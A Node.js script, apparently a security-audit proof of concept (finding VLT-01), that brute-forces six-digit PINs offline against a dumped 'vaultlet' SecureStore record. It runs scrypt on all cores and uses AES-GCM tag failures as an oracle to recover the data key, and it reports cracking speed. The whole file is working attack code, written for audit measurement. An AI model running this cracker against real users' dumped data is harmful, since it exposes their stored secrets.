/* eslint-disable */
/*
 * VLT-01 step 2: offline PIN search against a dumped SecureStore record, using only the
 * stored salt / params / sealed DEK (no app code, no device). Runs scrypt on all cores via
 * the libuv thread pool. Usage: UV_THREADPOOL_SIZE=<cores> node vlt01-crack.js dump.json from count
 */
const crypto = require('crypto');
const fs = require('fs');
const os = require('os');

const [file, fromArg, countArg] = process.argv.slice(2);
const dump = JSON.parse(fs.readFileSync(file, 'utf8'));
const s = dump.store;

// v2 (working tree): one JSON item. v1 (audited commit): three items.
let salt, params, sealed;
if (s['vaultlet.v2.pin']) {
  const rec = JSON.parse(s['vaultlet.v2.pin']);
  salt = Buffer.from(rec.salt, 'hex');
  params = rec.kdf;
  sealed = Buffer.from(rec.wrapped, 'hex');
} else {
  salt = Buffer.from(s['vaultlet.v1.pin.salt'], 'hex');
  params = JSON.parse(s['vaultlet.v1.pin.kdf']);
  sealed = Buffer.from(s['vaultlet.v1.dek.pin'], 'hex');
}
const iv = sealed.subarray(1, 13);
const ct = sealed.subarray(13, sealed.length - 16);
const tag = sealed.subarray(sealed.length - 16);

function tryKek(kek) {
  try {
    const d = crypto.createDecipheriv('aes-256-gcm', kek, iv, { authTagLength: 16 });
    d.setAAD(Buffer.from('vaultlet.dek.v1'));
    d.setAuthTag(tag);
    return Buffer.concat([d.update(ct), d.final()]);
  } catch {
    return null; // GCM tag mismatch = wrong PIN (a perfect oracle)
  }
}

const from = Number(fromArg);
const count = Number(countArg);
const maxmem = 256 * params.N * params.r;
const started = Date.now();
let next = from;
let done = 0;
let found = null;
const workers = Number(process.env.UV_THREADPOOL_SIZE || os.cpus().length);

function work() {
  if (found || next >= from + count) return Promise.resolve();
  const pin = String(next++).padStart(6, '0');
  return new Promise((resolve) =>
    crypto.scrypt(pin, salt, 32, { N: params.N, r: params.r, p: params.p, maxmem }, (err, kek) => {
      done += 1;
      const dek = !err && tryKek(kek);
      if (dek) found = { pin, dek: dek.toString('hex') };
      resolve();
    }),
  ).then(work);
}

Promise.all(Array.from({ length: workers }, work)).then(() => {
  const secs = (Date.now() - started) / 1000;
  const rate = done / secs;
  console.log(JSON.stringify({
    format: s['vaultlet.v2.pin'] ? 'v2 (working tree)' : 'v1 (cbdc898)',
    params, workers, tried: done, seconds: +secs.toFixed(1), guessesPerSec: +rate.toFixed(1),
    found: found && found.pin,
    dekMatchesTruth: found ? found.dek === dump.truth.dek : null,
    fullSpaceHoursAtThisRate: +(1e6 / rate / 3600).toFixed(2),
  }, null, 2));
});
